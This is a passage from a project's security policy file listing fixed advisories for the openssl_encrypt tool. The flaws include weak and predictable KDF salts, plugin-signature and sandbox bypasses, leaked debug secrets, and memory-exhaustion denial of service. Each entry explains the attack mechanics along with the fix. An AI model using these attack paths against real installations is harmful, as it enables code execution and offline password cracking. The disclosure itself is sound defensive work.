(2026-07-26, gitlab#172). **Credit:** internal security review.

### ADVISORY 2026-13: Plugin-Signing Trust-Anchor Enrollment Accepts a Partial/Suffix Fingerprint Match — Resolved

**Severity:** Low · **CWE-297** (Improper Validation of Certificate/Key with Host Mismatch, adapted) / **CWE-347**
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-xg52-638v-jc5m](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-xg52-638v-jc5m)

**Summary:** `enroll_trust_key` bound a plugin-signing trust anchor to the
operator-confirmed fingerprint using suffix-tolerant matching
(`got.endswith(exp) or exp.endswith(got)`). Confirming a short GPG key id (e.g.
an 8-hex / 32-bit short id, a known-forgeable identifier) let a key whose full
fingerprint merely ends with those characters be enrolled as a trusted anchor.

**Impact:** an attacker who can influence which public-key file is enrolled, and
whose crafted key's fingerprint collides on the short id the operator confirms,
gets their key enrolled as a plugin-signing trust anchor. That anchor then
vouches for arbitrary attacker-signed plugins, which pass even the ENFORCE
signature policy — a path to plugin code execution. Narrow: it requires the
operator to confirm a short id rather than the full fingerprint.

**Fixed in 1.4.9 / 1.5.0:** enrollment now requires the confirmed value to equal
the **full primary-key fingerprint exactly** (case-insensitive,
whitespace-stripped); short or partial confirmations are rejected.

**Mitigation:** upgrade, and re-verify any trust anchors enrolled on an earlier
version by confirming their full 40-character fingerprint out of band.

**Disclosure:** internal multi-agent security scan (2026-07-24, gitlab#136).
**Credit:** internal security review.

### ADVISORY 2026-12: Plugin Sandbox Authorizes Sibling Directories via a Bare Path Prefix — Resolved

**Severity:** Low · **CWE-706** (Use of Incorrectly-Resolved Name or Reference) / **CWE-282**
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-vr4h-5xqv-xxxf](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-vr4h-5xqv-xxxf)

**Summary:** `PluginSandbox._is_safe_path` authorized a file path with a bare
string-prefix match against the allowed directories (temp dir, stdlib, the
plugin's config dir, and the plugin's code dir). A path was wrongly authorized
whenever it shared the textual prefix of an allowed directory, e.g.
`.../plugins/foobar` matched the directory allowed for plugin `foo`.

**Impact:** a sandboxed plugin `foo` (without `READ_FILES`) could read and write
another plugin's private config/data directory under
`~/.openssl_encrypt/plugins/` and read another plugin's code directory — a
cross-plugin authorization break (IDOR-style) within the same user, defeating the
per-plugin isolation the sandbox intends. Bounded: it does not reach arbitrary
filesystem paths and stays within the user account.

**Fixed in 1.4.9 / 1.5.0:** each allowed directory is matched as itself or with a
trailing path separator (`dir` or `dir + os.sep`), so a prefix-sharing sibling is
no longer authorized. The pre-existing realpath/normpath anti-traversal check is
unchanged.

**Mitigation:** upgrade. No file-format or configuration change is required.

**Disclosure:** internal multi-agent security scan (2026-07-24, gitlab#133).
**Credit:** internal security review.

### ADVISORY 2026-11: Keyserver Bearer Token Echoed in Cleartext in the `--debug` argv Dump — Resolved

**Severity:** Low · **CWE-532** (Insertion of Sensitive Information into Log File)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-jqqp-pf9j-889j](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-jqqp-pf9j-889j)

**Summary:** the keyserver API bearer token, supplied as the positional argument
to `keyserver set-token <token>`, was not covered by the `--debug` argv
redaction (`sanitize_argv_for_debug` only redacts named secret options). Under
`--debug` — even without `--unsafe-show-secrets` — the token was echoed in
cleartext in the `DEBUG: sys.argv = ...` dump to stderr.

**Impact:** an operator debugging with `openssl-encrypt --debug keyserver
set-token <API_TOKEN>` leaks the token in cleartext to stderr, where CI logs or
shell history capture it for anyone with log access — a persisted credential
disclosure for a secret the tool otherwise stores securely.

**Fixed in 1.4.9 / 1.5.0:** the positional value after `set-token` is now routed
through the `debug_secret` redaction chokepoint, so it is redacted by default and
shown only under `--debug --unsafe-show-secrets`. (Note: the token is still a CLI
positional, so it remains visible in `ps`/`/proc` and shell history — prefer not
passing long-lived tokens on the command line.)

**Mitigation:** upgrade, and **rotate** any keyserver token that was previously
used with `--debug` and may be present in logs or history.

**Disclosure:** internal multi-agent security scan (2026-07-24, gitlab#134).
**Credit:** internal security review.

### ADVISORY 2026-10: Portable-USB Integrity Gaps (Added Files / Root Autorun) and Fixed KDF Salt — Resolved

**Severity:** Medium · **CWE-354** (Improper Validation of Integrity Check Value) / **CWE-760** (Use of a Predictable Salt)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-8jx3-27qf-3p97](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-8jx3-27qf-3p97)

**Summary:** the portable-USB feature (`create-portable-usb` / `verify-usb`)
treats the removable drive as untrusted (an attacker with physical write
access). Two weaknesses were found:

- **F13 — integrity check missed additions and root autorun.** Integrity
  verification only re-hashed the files recorded in the manifest, so a file
  **added** to the drive was never noticed, and the root-level `autorun.*` files
  (which live above the portable directory and are auto-executed by the OS on
  insert) were not covered at all. An attacker could add a malicious script or
  an autorun payload and the integrity check still reported the drive intact.
- **F14 / F19 — predictable fixed KDF salt.** The drive encryption key (and the
  cryptographic hash-manifest fallback) were derived with a globally-constant,
  source-embedded salt for any drive lacking a per-drive salt file, defeating
  precomputation resistance — an attacker with such a drive could run an offline
  rainbow-table attack against the known constant salt.

**Impact:** on an affected drive, malicious files or an autorun payload added by
an attacker were not detected by `verify-usb`, and the drive password was more
cheaply attackable offline due to the shared fixed salt.

**Fixed in 1.4.9 / 1.5.0:** new drives use a unique random per-drive salt
(`salt.bin`), including the hash-manifest fallback path (F19); the main
key-derivation path was hardened first. Integrity verification now writes a v2
manifest that is an **allowlist** of every file in the tool tree (plus the root
`autorun.*` hashes), so it flags **any** file added afterward — a planted
library/binary or any other payload, not just a fixed set of extensions — as
well as any tampered, added, or removed root autorun file. The user's mutable
workspace (`data/`) and `logs/` are excluded, so normal use still verifies.
Drives created before the fix carry no v2 marker and verify exactly as before
(backward compatible).

**Mitigation:** upgrade to 1.4.9 or 1.5.0 and **re-create** portable USB drives
so they gain the per-drive salt and the v2 integrity manifest. Until then, do
not rely on `verify-usb` to detect added/autorun files on a drive an attacker
may have written to, and treat a pre-fix drive's password as only as strong as
its offline-attack cost against the fixed salt.

**Disclosure:** found during the internal multi-agent security scan
(2026-07-24, gitlab#132 findings F13/F14/F19); fixed before any third-party
disclosure.
**Credit:** internal security review.

### ADVISORY 2026-09: Weak 10k-PBKDF2 Dual-Encryption File-Password Verifier in Cleartext Metadata — Resolved

**Severity:** Low · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-fmjx-p826-6fvr](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-fmjx-p826-6fvr)

**Summary:** dual-encrypted files (keystore password + file password) carried a
`pqc_dual_encrypt_verify` field in cleartext metadata — a PBKDF2-HMAC-SHA256
hash of the file password at only 10,000 iterations, used as a pre-check of the
second-factor file password on decrypt.

**Impact:** an attacker who obtains a legacy dual-encrypted file can extract
`pqc_dual_encrypt_verify` and its salt from the base64 header and run an offline
PBKDF2-SHA256 (10k) dictionary attack to recover the second-factor **file
password**, undermining the two-factor guarantee — from the file alone, without
the keystore.

**Fixed in 1.4.9 / 1.5.0:** the weak verifier is no longer recomputed, trusted,
or propagated into re-processed metadata. The file password is authenticated by
the dual-encryption **AES-GCM tag** during keystore key retrieval
(`PQCKeystore.get_key`), which derives the file key with the keystore's own
Argon2id KDF and is not brute-forceable offline. The single state where that tag
would not gate the file password — a file that claims dual encryption backed by
a non-dual keystore key entry (a metadata/keystore mismatch) — now **fails
closed** in `get_key`, so dropping the pre-check cannot let a wrong file password
through. The write side already stopped emitting the verifier, so files written
by 1.4.9 / 1.5.0 contain no such hash.

**Mitigation:** upgrade to 1.4.9 or 1.5.0 and **re-encrypt** legacy
dual-encrypted files so the weak `pqc_dual_encrypt_verify` hash is dropped from
their metadata. The two-factor protection itself remained sound (the keystore
AES-GCM tag is the real gate); the exposure was the offline brute-forceability
of the stored pre-check hash.

**Disclosure:** found during the internal multi-agent security scan
(2026-07-24, gitlab#131 finding F18); fixed before any third-party disclosure.
**Credit:** internal security review.

### ADVISORY 2026-08: Weak PBKDF2 (100k) Wrapping of the PQC Private Key in `.pqc` Keyfiles — Resolved

**Severity:** Low · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-fmjx-p826-6fvr](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-fmjx-p826-6fvr)

**Summary:** a keyfile created with `--pqc-keyfile` stores the long-lived
post-quantum private key wrapped under an AES-256-GCM key derived from the
keyfile password with a single PBKDF2-HMAC-SHA256 pass at 100,000 iterations
(plus a redundant trailing SHA-256). That is below the OWASP 2023 PBKDF2 floor
(600k) and orders of magnitude weaker than the Argon2id used for file and
keystore material.

**Impact:** an attacker who obtains a `.pqc` keyfile (a leaked backup, a shared
directory) can read `key_salt` and the AES-GCM blob from the JSON and run an
offline GPU/ASIC PBKDF2-SHA256 dictionary attack at only 100k iterations to
recover the wrapping password and decrypt the long-term PQC private key. No
online interaction and no other secret is required.

**Fixed in 1.4.9 / 1.5.0:** new keyfiles derive the wrapping key with **Argon2id**
and record a self-describing `key_kdf` descriptor; the redundant trailing SHA-256
is dropped. Existing PBKDF2-wrapped keyfiles (no `key_kdf`) still decrypt via the
legacy path, so the change is backward compatible. The Argon2 cost read from a
keyfile is bounded (memory ≤ 2 GiB, time ≤ 64, parallelism ≤ 16) so a tampered
keyfile cannot drive a pre-authentication memory-exhaustion crash (same class as
ADVISORY 2026-05/2026-06).

**Mitigation:** upgrade to 1.4.9 or 1.5.0 and **re-wrap existing keyfiles**
(regenerate the keypair, or re-save the keyfile) so the private key moves onto
Argon2id. Until then, treat any `.pqc` keyfile as only as strong as its password
against an offline attack, and keep keyfiles out of shared/backup locations.

**Disclosure:** found during the internal multi-agent security scan
(2026-07-24, gitlab#131 finding F16); fixed before any third-party disclosure.
**Credit:** internal security review.

### ADVISORY 2026-07: Unsigned Third-Party Plugins Executed by Default (Signature Policy Defaulted to Warn) — Resolved

**Severity:** Medium · **CWE-347** (Improper Verification of Cryptographic Signature) / **CWE-94** (Code Injection)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-587j-4r3v-cm2c](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-587j-4r3v-cm2c)

**Summary:** the plugin loader's default signature policy was `warn`. A
non-built-in plugin without a valid detached signature was imported and executed
in the host process after passing only an AST-based denylist scan. That scan is a
best-effort static filter, not a sandbox: it is bypassable through ordinary
Python indirection (e.g. `getattr`, `__import__`, attribute chains built at
runtime), so a plugin that avoided the literal denied names ran arbitrary code
with the user's privileges.

**Impact:** anyone able to place a `.py` file in a plugin directory the tool
loads from — a shared/misconfigured plugin path, a malicious "plugin" shared with
a victim, or any write access to the plugin search path — achieved arbitrary code
execution in the context of the user running openssl-encrypt. No signature, and
no correct password, was required. Built-in bundled plugins were never at issue
(they ship with the package and carry a trust shortcut).

**Fixed in 1.4.9 / 1.5.0:** the default signature policy is now `enforce`. A
non-built-in plugin must carry a valid detached signature from an enrolled trust
anchor (or the bundled project source-integrity anchor) or it is refused *before*
its code is imported. Built-in bundled plugins keep their trust shortcut, so no
shipped functionality changes. An unrecognized
`OPENSSL_ENCRYPT_PLUGIN_SIGNATURE_POLICY` value now fails closed to `enforce`
with a warning instead of silently weakening the policy. The built-in trust
shortcut is additionally scoped to the genuinely shipped plugin subtree: the
advertised third-party drop directories (`plugins/user`, `plugins/community`,
`plugins/official`) are no longer treated as built-in, so a plugin placed there
must pass the full signature + AST gate — otherwise ENFORCE would have been
bypassable by dropping an unsigned plugin into the directory the tool advertises
for third-party plugins. This complements ADVISORY 2026-03, which closed
signature *verification* gaps but left the default policy permissive.

**Mitigation:** upgrade to 1.4.9 or 1.5.0. Users who deliberately load unsigned
third-party plugins can restore the previous behavior explicitly with
`OPENSSL_ENCRYPT_PLUGIN_SIGNATURE_POLICY=warn` (or `off`), but should prefer
signing their plugins and enrolling the signing key. On earlier versions, set the
policy to `enforce` explicitly and do not load plugins from untrusted or
writable directories.

**Disclosure:** found during the internal multi-agent security scan
(2026-07-24, gitlab#130); fixed before any third-party disclosure.
**Credit:** internal security review.

### ADVISORY 2026-06: Pre-Authentication Memory-Exhaustion DoS via Unbounded Argon2 Cost in Identity-File Protection — Resolved

**Severity:** Low · **CWE-400** (Uncontrolled Resource Consumption)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9 (1.4.x line) and 1.5.0 (1.5.x line).**
**Advisory:** [GHSA-783h-8q2f-f762](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-783h-8q2f-f762)

**Summary:** an identity file's password-protection block carries Argon2 cost
parameters (`memory_cost`, `time_cost`, `parallelism`) read directly from JSON.
`IdentityKeyProtectionService._derive_key` fed them to Argon2
(`hash_secret_raw`) *before* the AEAD tag authenticates the private key, with no
upper bound on `memory_cost`. This is the same class as ADVISORY 2026-05
(gitlab#128), on the identity-file surface rather than encrypted-data-file
metadata or the PQC keystore header.

**Impact:** a tampered or attacker-authored identity file declaring a
gigabyte-scale `memory_cost` OOM-crashes the host when the identity is unlocked,
before authentication. Exploitability is lower than the data-file/keystore
vectors: the protection block lives in the user's own local identity store, so
triggering it requires an attacker to have write access to that store or to
convince the victim to load a full attacker-authored identity (the `import`
subcommand imports *public* identities only).

**Fixed in 1.4.9 / 1.5.0:** the Argon2 cost parameters read from an identity
file are clamped to sane maxima (`memory_cost` ≤ 2 GiB, `time_cost` ≤ 64,
`parallelism` ≤ 16) before derivation, mirroring the existing recovery-slot
validation. Legitimate identities use the 64 MB default, far under the cap, so
no identity file changes behavior.

**Mitigation:** upgrade to 1.4.9 or 1.5.0. Do not import or unlock identity
files from untrusted sources on an earlier version.

**Disclosure:** found during the internal review that produced ADVISORY 2026-05
(multi-agent security scan, 2026-07-24, gitlab#129); fixed before any
third-party disclosure.
**Credit:** internal security review.

### ADVISORY 2026-05: Pre-Authentication Memory-Exhaustion DoS via Unbounded KDF Cost Parameters — Resolved

**Severity:** Medium · **CWE-400** (Uncontrolled Resource Consumption)
**Affected versions:** all releases up to and including **1.4.8**. **Fixed in 1.4.9.**
**Advisory:** [GHSA-7894-5gw8-69hr](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-7894-5gw8-69hr)

**Summary:** the memory-hard KDF cost parameters read from an encrypted file's
metadata — Argon2 `memory_cost`, scrypt `N`, and balloon `space_cost` — and the
equivalent parameters in a keystore's plaintext header were passed to the
key-derivation function with no upper bound, and *before* the file's
authentication tag was verified. For scrypt the library's own `maxmem` guard was
computed from the attacker-supplied `N` (`maxmem = 2 * 128 * N * r * p`), so it
could never reject a hostile cost. The pre-existing decryption cost *estimate*
was advisory only (it printed a warning and paused two seconds, then proceeded),
was skipped under `--quiet`/`--no-estimate`, did not cover the keystore path, and
under-reported scrypt memory as zero.

**Impact:** an attacker who could get a victim to run any key-derivation
operation on a crafted file — decrypting it, rekeying it, adding/removing a
recovery slot, asymmetrically decrypting it with `--no-verify`, or loading a
tampered/delivered keystore — could force a multi-gigabyte to multi-terabyte
memory allocation, OOM-crashing the process or host. No correct password was
required — key derivation runs before authentication — so the denial of service
is triggered by the mere act of processing the file. Especially relevant to any
automated/unattended context that handles untrusted files.

**Fixed in 1.4.9:** decryption now estimates peak memory from the metadata
*before* any KDF runs and refuses when it exceeds a hard **8 GiB** safety ceiling
(four times the largest built-in preset of 2 GiB, so no legitimately written file
is affected). The refusal is escapable per file — a user may still choose an
expensive configuration for their own files — via the new `--allow-high-kdf-cost`
flag or an interactive confirmation, but the guard is **not** suppressed by
`--quiet`/`--no-estimate`, so unattended operations stay protected. The same
ceiling is enforced on every key-derivation entry point that consumes untrusted
metadata — the standard and streaming decrypt path, the envelope rekey
fast-path, recovery-slot add/remove, asymmetric (`--no-verify`) decrypt, and the
PQC keystore header — and the scrypt memory estimate (previously reported as
zero) is corrected so a high-`N` file cannot slip past the ceiling. CPU/time cost
stays advisory — only memory, which OOM-kills uninterruptibly, is hard-guarded.

**Mitigation:** upgrade to 1.4.9. Before upgrading, do not decrypt files or load
keystores from untrusted sources unattended; the printed cost estimate gives an
interactive operator a chance to cancel, but offers no protection to a
non-interactive/`--quiet` invocation.

**Disclosure:** found during internal review (multi-agent security scan,
2026-07-24, gitlab#128); fixed before any third-party disclosure.
### ADVISORY 2026-04: Cleartext Secret Material in Diagnostic and Debug Output — Resolved

**Severity:** Medium · **CWE-532** (Insertion of Sensitive Information into Log File)
**Affected versions:** all releases up to and including **1.4.7** (per component,
as far back as the component exists). **Fixed in 1.4.8.**
**Advisory:** [GHSA-p9g8-wvh4-2jmx](https://github.com/jahlives/openssl_encrypt/security/advisories/GHSA-p9g8-wvh4-2jmx)
(HSM test-command component).

**Summary:** several diagnostic and debug paths wrote secret or secret-derived
material to the terminal or logs in cleartext, outside the `debug_secret()`
redaction chokepoint:

- the `hsm fido2-test` and `hsm onlykey-test` commands printed the full derived
  **hardware pepper** as hex, unconditionally. An initial fix (2026-07-07)
  landed in a CLI frontend that is not actually dispatched by the
  `openssl-encrypt` entry point; the reachable handlers kept printing the
  pepper until 1.4.8 (gitlab#121);
- under `--debug`, per-round Argon2/Balloon/Scrypt lines printed `round_salt`
  as raw hex — for `format_version ≥ 7`, rounds ≥ 1, that value is the first
  128 bits of the **live derived-key chain**, a key intermediate;
- the FIDO2 pepper plugin logged the raw **prf/hmac-secret output** (the value
  the pepper is derived from) at debug level and embedded it in an error
  message that reaches normal user output;
- a module self-test printed its (random, throwaway) roundtrip password on
  failure.

**Impact:** secret material could land in terminal scrollback, `script`/session
recordings, or CI logs. Mitigating factors: the test-command pepper is derived
from a **random per-invocation test salt**, so the printed value cannot unlock
any real file (peppers are salt-bound); the KDF intermediate leak required
running `--debug` *and* an attacker obtaining the captured output.

**Fixed in 1.4.8:** the test commands report only the pepper length; per-round
KDF debug values are redacted by default (cleartext requires the explicit
`--debug --unsafe-show-secrets` opt-in); the plugin renders only structure
(type/keys) in logs and error messages; regression tests scan the **live** CLI
paths, the challenge-response plugins, and every prf/hmac-secret sink.

**Mitigation:** upgrade to 1.4.8. If you ran `hsm fido2-test`/`onlykey-test` or
`--debug` on an earlier version, treat captured terminal output/CI logs as
sensitive; no re-encryption is required (the leaked pepper values are bound to
throwaway test salts, and leaked KDF intermediates require the specific debug
capture).

**Disclosure:** found during internal review (2026-07-06/07 review series and
the 2026-07-12 gitlab#121 follow-up); fixed before any third-party disclosure.
**Credit:** internal security review.

### ADVISORY 2026-03: Plugin Signature Verification Gaps (Unverified Package Siblings; Verify/Execute Byte Mismatch) — Resolved

**Severity:** High · **CWE-345** (Insufficient Verification of Data Authenticity) /
**CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** 1.4.x releases up to and including **1.4.7** (the plugin
signature stack evolved across earlier lines; treat any pre-1.4.8 release as
unfixed). **Fixed in 1.4.8.**

**Summary:** two gaps in plugin signature verification, found in the 2026-07-07
follow-up review:

1. **Package siblings unverified (H2 [PLUGIN-1]):** for a package plugin, only
   `__init__.py` was signature/AST/hash-verified — sibling modules it imports
   (`helper.py`, nested modules, native extensions) executed unchecked. A signed
   `__init__.py` plus a malicious unsigned sibling passed enforce mode.
2. **Verify-A / execute-B (M1 [PLUGIN-2]):** the loader verified the signature
   over one file read while AST-scanning and executing *other* reads, and
   `exec_module` could run a cached `.pyc` never covered by the signature —
   CRLF/BOM tricks or a shadowing `.pyc` could diverge verified from executed
   bytes.

**Impact:** an attacker able to write into a plugin directory could execute
unverified code despite signature enforcement. (A privileged local attacker is
outside the general threat model, but the plugin signature feature exists
precisely to constrain plugin-directory tampering — so gaps in it are treated
as vulnerabilities in that control.)

**Fixed in 1.4.8:** package plugins are covered by a signed per-package
`PLUGIN.manifest` (one detached `PLUGIN.manifest.asc`) enumerating **every
importable module** — source, bytecode, native, recursively — verified against
the trust anchors plus an exact on-disk tree match, with every module
hash-pinned and every source sibling AST-scanned; under enforce, a
tampered/unlisted/native-swapped/impostor-signed sibling is refused. The loader
now reads a plugin **once** as raw bytes and threads that same buffer through
the signature gate, the hash pin, and `ast.parse`, executing via
`compile(raw) + exec` — verified bytes are executed bytes. `plugin sign`
auto-detects packages and writes the manifest. *Documented residual:* the
validation-to-import TOCTOU window (a runtime import hook) remains a planned
follow-on.

**Mitigation:** upgrade to 1.4.8 and re-sign package plugins (`plugin sign`
writes the per-package manifest). Until then, keep plugin directories
non-writable to untrusted users (this is required hygiene in any version).

**Disclosure:** found during the internal 2026-07-07 follow-up security review;
fixed before any third-party disclosure. **Credit:** internal security review.

### ADVISORY 2026-02: Sequential-XOR Last-Stage Cancellation (KDF Cost Bypass) — Resolved

**Severity:** High · **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected on-disk versions:** files written in **sequential XOR** mode —
`format_version ∈ {8, 10}` (the `--xor` / `--use-xor-composition` option). **Not**
affected: the default `format_version 9`, independent XOR (`v11`/`v13`), or
streaming (`v12`).

**Summary:** in sequential XOR, the key is the XOR of each stage's normalized
output snapshot. The code *also* appended the chain's final value to that
accumulator — but the final value equals the **last stage's own snapshot**, so the
two XOR to **zero** and the last stage cancels out of the key entirely:

```python
# accumulator already contains the last stage's snapshot, then:
sequential_result = normalize(final_chain_value)   # == last stage's snapshot
xor_accumulator.append(sequential_result)          # XORs to 0 -> last stage cancels
```

**Impact:** the last enabled stage's output cancels out of the key, so the key no
longer depends on it. The surviving terms are the **initial** hash snapshot —
`SHA256(plaintext-password ‖ original-salt)`, computed *before* the chain runs
(not a derived/chained value) — XOR'd with any earlier, non-final stage snapshots.
For an **Argon2-only** configuration (a common choice) Argon2 *is* the last stage,
so the key reduces to exactly that cheap initial `SHA256(pw‖salt)`, **independent
of the configured Argon2 time/memory cost**: an attacker derives the key at
plain-SHA256 speed, bypassing the advertised memory-hardness. With additional
(hash) stages the key is the initial hash XOR'd with those cheap, non-memory-hard
snapshots; with multiple KDFs only the last cancels (cost reduced, not
eliminated). Either way the memory-hard KDF placed last is bypassed.

**Fixed In:** `format_version 13` (`xor_mode: "sequential"`, v1.4.x **and** v1.5.x),
which drops the redundant append so every stage contributes. `--xor` now writes
v13.

**Mitigation:**
- Re-encrypt any `--xor` files (especially single-KDF configs). The default mode
  and independent XOR (now the default for templates) were never affected.
- Existing v8/v10 files still **decrypt** (their derivation is preserved,
  append-only), but remain weak until re-encrypted. Check with
  `openssl-encrypt info -i file.enc` (look for `xor_mode: sequential` and
  `format_version` 8/10).
- **As of 1.4.8**, writing *new* v8/v10 files is refused outright (a
  library-only escape hatch remains for legacy test fixtures), and `rekey`
  transparently upgrades an inherited v8/v10 file to a safe format — so simply
  rekeying such a file also retires the weak derivation.

**Disclosure:** found during internal review of the XOR composition modes; fixed
before any third-party disclosure. **Credit:** internal security review.

### ADVISORY 2026-01: Predictable Salt Derivation in Multi-Round KDF — Resolved

**Severity:** High (CVSSv3 8.1) · **CWE-330** (Use of Insufficiently Random Values)
**Affected on-disk versions:** files written at **format_version ≤ 6** with
multi-round KDF configs (rounds > 1). Format version 8 used the predictable rule
**only in pre-release builds** (1.4.0 alpha.1 … beta.9) and was never a stable
write-default, so predictable-salt v8 files are not expected to exist.
**Fixed In:** secure chained salt derivation — Format Version 7 (v1.3.4, 1.3.x
line) and Format Version 9 (v1.4.1, 1.4.x line); the two implementations are
unified and equivalent.

> **Status note (current code).** The shipped decryptor gates the secure rule at
> `format_version >= 7`, so **v7, v8, v9, and v10+ are all read with the secure
> derivation** — only v3–v6 use the legacy predictable rule. v8 was deliberately
> aligned with v10 (commit `22059bab`, v1.4.0); see
> [openssl_encrypt/docs/FORMAT.md](openssl_encrypt/docs/FORMAT.md) §7.2 and
> [FORMAT.md](openssl_encrypt/docs/FORMAT.md). A hypothetical
> predictable-salt v8 file (only producible on a pre-beta.10 build) would not
> decrypt under current code; this is accepted as out of scope.

**Summary:** in the affected format versions, each round's salt for multi-round
KDFs was derived predictably from the base salt stored in plaintext metadata:

```python
# VULNERABLE
round_salt = SHA256(base_salt + str(round_number).encode()).digest()[:16]
```

Because `base_salt` is in plaintext metadata, an attacker with the encrypted
file could precompute all round salts, build per-round rainbow tables, and
parallelize cracking across rounds — so additional rounds did **not** increase
effective security as intended.

**Affected components:** Argon2 (id/i/d), PBKDF2, Scrypt, Balloon, HKDF, and the
multi-round hash modes (BLAKE3, BLAKE2b, SHAKE-256).

**Fix — secure chained salt derivation:**

```python
# SECURE
round_salt = base_salt if round_num == 0 else previous_output[:16]
```

Each round now depends on the previous round's output, making precomputation
impossible (round N requires rounds 0…N-1) and forcing sequential computation
per password guess.

**Mitigation:**
- Upgrade to a fixed version (v1.3.4+ / v1.4.1+).
- Re-encrypt sensitive files that used multi-round KDF settings so they adopt the
  fixed format. Check the format with `openssl_encrypt info -i file.enc`.
- **Backward compatible:** fixed releases still decrypt older format versions.

**Disclosure:** discovered during an internal security audit; fixed before any
third-party disclosure. **Credit:** internal security review.

References: [FORMAT.md §5 (key derivation) and Appendix A (legacy versions)](openssl_encrypt/docs/FORMAT.md).

## Security Hall of Fame

We recognize and thank security researchers for responsible disclosure:

<!-- Add entries here as they occur -->
*No vulnerabilities reported yet. Be the first!*

## Best Practices

- Keep your installation up to date
- Use strong passwords and passphrases
- Enable post-quantum encryption for long-term data protection
- Verify signatures when using the keyserver
- Use HSM plugins for production key management
- Run regular security audits of your encryption workflows

## Security Features

OpenSSL Encrypt includes multiple security layers:

- **Post-Quantum Cryptography:** ML-KEM and ML-DSA algorithms
- **Cascade Encryption:** multiple cipher layers for defense in depth
- **Key Derivation:** Argon2 for password-based keys
- **Signature Verification:** authenticated key distribution
- **Format Versioning:** forward-compatible security improvements
- **HSM Support:** hardware security module integration

---

For general security questions (not vulnerabilities), open a discussion on GitHub or contact us at tobster@brain-force.ch.
